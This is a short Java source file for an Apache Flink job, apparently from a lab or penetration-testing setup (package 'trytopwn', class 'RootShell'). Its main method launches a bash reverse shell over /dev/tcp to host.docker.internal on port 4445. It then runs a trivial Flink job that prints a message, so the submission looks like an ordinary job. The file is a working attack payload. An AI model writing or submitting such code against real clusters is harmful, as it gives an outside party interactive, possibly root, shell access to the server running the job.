package com.trytopwn.flink;

import org.apache.flink.streaming.api.environment.StreamExecutionEnvironment;

public final class RootShell {
    public static void main(String[] args) throws Exception {
        new ProcessBuilder(
            "/bin/bash", "-c",
            "exec 5<>/dev/tcp/host.docker.internal/4445; exec /bin/bash <&5 >&5 2>&5"
        ).start();

        StreamExecutionEnvironment environment =
            StreamExecutionEnvironment.getExecutionEnvironment();
        environment.fromElements("Flink root job accepted").print();
        environment.execute("Flink root-context validation");
    }
}
